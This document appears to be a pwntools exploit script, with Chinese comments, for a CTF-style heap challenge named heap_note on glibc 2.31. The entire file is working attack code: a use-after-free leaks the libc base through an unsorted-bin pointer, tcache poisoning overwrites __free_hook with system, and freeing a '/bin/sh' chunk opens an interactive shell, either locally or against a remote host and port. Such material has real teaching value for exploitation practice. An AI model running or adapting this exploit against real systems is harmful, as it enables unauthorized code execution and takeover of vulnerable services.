#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
heap_note 利用脚本
=====================================================================
利用链: UAF -> unsorted bin leak -> tcache poisoning -> __free_hook -> system

目标环境: Ubuntu 20.04 x86_64 / glibc 2.31
运行方式:
    cd exp
    python3 exp.py              # 本地利用
    python3 exp.py REMOTE HOST=127.0.0.1 PORT=9999   # 远程利用

注意:
  - glibc 2.34+ 已移除 __malloc_hook / __free_hook，本脚本不适用。
  - 请使用 Ubuntu 20.04 (glibc 2.31) 的物理机 / 虚拟机 / 原生 WSL2 发行版。
    实测 Docker Desktop 的 ubuntu:20.04 镜像中 __free_hook 位于只读区，
    写入会 SIGSEGV，请勿在该环境验证。
  - UNSORTED_FD_OFF 是本题 libc (2.31-0ubuntu9.17) 的实测值。
    若换用其他 libc，用本地调试求 offset = leak - p.libc.address 后修改。
"""

from pwn import *

# ---------------------------------------------------------------------
# 基础配置
# ---------------------------------------------------------------------
context.arch = 'amd64'
context.os   = 'linux'
context.log_level = 'info'

BINARY    = '../src/heap_note'
LIBC_PATH = '/lib/x86_64-linux-gnu/libc.so.6'

if args.REMOTE:
    p = remote(args.HOST or '127.0.0.1', int(args.PORT or 9999))
    # 远程场景需要从题目附件加载对应 libc；这里优先用本地系统 libc
    libc = ELF(LIBC_PATH, checksec=False)
    local_libc_base = None          # 远程无本地进程可读映射
else:
    p = process(BINARY)
    # 进程刚启动时立即读一次 libc 基址并缓存。
    # 这样不受 glibc 构建小版本影响，WSL2 / 云主机 / 物理机都适用。
    local_libc_base = p.libc.address
    libc = ELF(LIBC_PATH, checksec=False)

# 环境兼容性早检查：glibc 2.34+ 已移除 __free_hook，给出明确提示而不是 KeyError
if '__free_hook' not in libc.sym:
    log.error('当前 libc 中没有 __free_hook 符号，说明 glibc >= 2.34。')
    log.error('本题必须使用 Ubuntu 20.04 / glibc 2.31，请先确认：ldd --version | head -1')
    raise SystemExit(1)

elf = ELF(BINARY, checksec=False)

# ---------------------------------------------------------------------
# 交互封装：按提示逐字段发送，避免 read() 与换行符的残留问题
# ---------------------------------------------------------------------
def add(idx, size, data):
    p.sendlineafter(b'Choice: ', b'1')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.sendlineafter(b'Size: ', str(size).encode())
    p.sendlineafter(b'Length: ', str(len(data)).encode())
    p.sendafter(b'Content: ', data)

def delete(idx):
    p.sendlineafter(b'Choice: ', b'2')
    p.sendlineafter(b'Index: ', str(idx).encode())

def edit(idx, data):
    p.sendlineafter(b'Choice: ', b'3')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.sendlineafter(b'Length: ', str(len(data)).encode())
    p.sendafter(b'Content: ', data)

def show(idx):
    p.sendlineafter(b'Choice: ', b'4')
    p.sendlineafter(b'Index: ', str(idx).encode())
    # 注意：show_note() 不带 "Content: " 提示，直接 write() 用户区。
    # 前 8 字节就是 chunk 的 fd/bk 指针。
    return p.recvn(8)

# =====================================================================
# Step 1 — 泄露 libc 基址
# =====================================================================
# 申请一个大于 tcache 上限的 chunk (0x420 -> chunk size 0x430)，
# free 后它会进入 unsorted bin，其 fd/bk 指向 main_arena + 0x68。
# 再用一个小的 guard chunk 防止它与 top chunk 合并。
log.info('Step 1: leak libc via UAF read of unsorted-bin fd')
add(0, 0x420, b'A' * 8)
add(1, 0x20,  b'G' * 8)
delete(0)

leak = u64(show(0).ljust(8, b'\x00'))
log.success('unsorted bin fd = %s' % hex(leak))

# unsorted bin 的 fd 指向 main_arena 的 bins[0]（即 main_arena + 0x68）。
# main_arena 不在动态符号表中，且它与 __malloc_hook 的距离随 glibc 构建版本
# 变化（Ubuntu 20.04 早期为 __malloc_hook+0x10，9.17 为 __malloc_hook-0x5ff8），
# 因此不能硬编码公式。
# 参考偏移（仅供远程场景使用）：
#   glibc 2.31-0ubuntu9.17 (Docker Desktop 镜像):  0x1e6be0
#   glibc 2.31-0ubuntu9.18 (WSL2 原生 20.04.6):   0x1ecbe0   ← 2026-12-04 实测
# 两者相差 0x6000：同一 2.31 的不同小版本，main_arena 位置并不相同。
# 因此本地演示一律用进程映射实测值，不要依赖下面这个常量。
UNSORTED_FD_OFF = 0x1e6be0

if not args.REMOTE:
    # 本地：用启动时缓存的 libc 基址校准，顺便打印实测偏移便于讲解
    libc_base = local_libc_base
    measured_off = leak - libc_base
    log.info('实测 unsorted fd 相对 libc 偏移 = %s' % hex(measured_off))
    if measured_off != UNSORTED_FD_OFF:
        log.warning('与参考常量 %s 不同（libc 小版本差异），本次以实测值为准。'
                    % hex(UNSORTED_FD_OFF))
else:
    # 远程：没有本地进程可读映射，只能用题目 libc 对应的偏移常量
    libc_base = leak - UNSORTED_FD_OFF

log.success('libc base = %s' % hex(libc_base))

if libc_base & 0xfff != 0:
    log.warning('libc base 不是页对齐，偏移不对。')
    log.warning('本地可打印实测偏移 offset = leak - p.libc.address 后填入 UNSORTED_FD_OFF。')
    raise SystemExit(1)

free_hook = libc_base + libc.sym['__free_hook']
system    = libc_base + libc.sym['system']
binsh     = next(libc.search(b'/bin/sh\x00')) + libc_base
log.info('__free_hook = %s' % hex(free_hook))
log.info('system      = %s' % hex(system))

# =====================================================================
# Step 2 — tcache poisoning 劫持 __free_hook
# =====================================================================
# 申请两个 0x20 的 chunk（chunk size 0x30，tcache bin index 1），
# 依次释放后链表为 idx3 -> idx2 -> NULL，count = 2。
# 利用 UAF 只改 idx3 的 fd（即 next 指针，8 字节），不碰 key 字段，
# 从而绕过 glibc 2.31 的 tcache double-free 检测。
log.info('Step 2: tcache poisoning -> __free_hook')
add(2, 0x20, b'B' * 8)
add(3, 0x20, b'C' * 8)
delete(2)
delete(3)

edit(3, p64(free_hook))     # idx3->next = __free_hook，key 保持 tcache

add(4, 0x20, p64(0))        # 取出 idx3，tcache 头变成 __free_hook
# 第二次 add 直接拿到 __free_hook 地址，并在 Content 中写入 system。
# 注意：不能在 add 之后再 edit——edit 的 printf 会触发 malloc，
# 而此时 tcache 头已被污染，malloc 会返回非法地址导致 SIGSEGV。
add(5, 0x20, p64(system))   # __free_hook = system
log.success('__free_hook 已改写为 system')

# =====================================================================
# Step 3 — 触发
# =====================================================================
# free() 开头会检查 __free_hook，若非 NULL 则调用 hook(mem)。
# 只要让被 free 的 chunk 内容以 "/bin/sh\0" 开头即可 getshell。
log.info('Step 3: free("/bin/sh") -> system("/bin/sh")')
add(6, 0x20, b'/bin/sh\x00')
delete(6)

p.interactive()
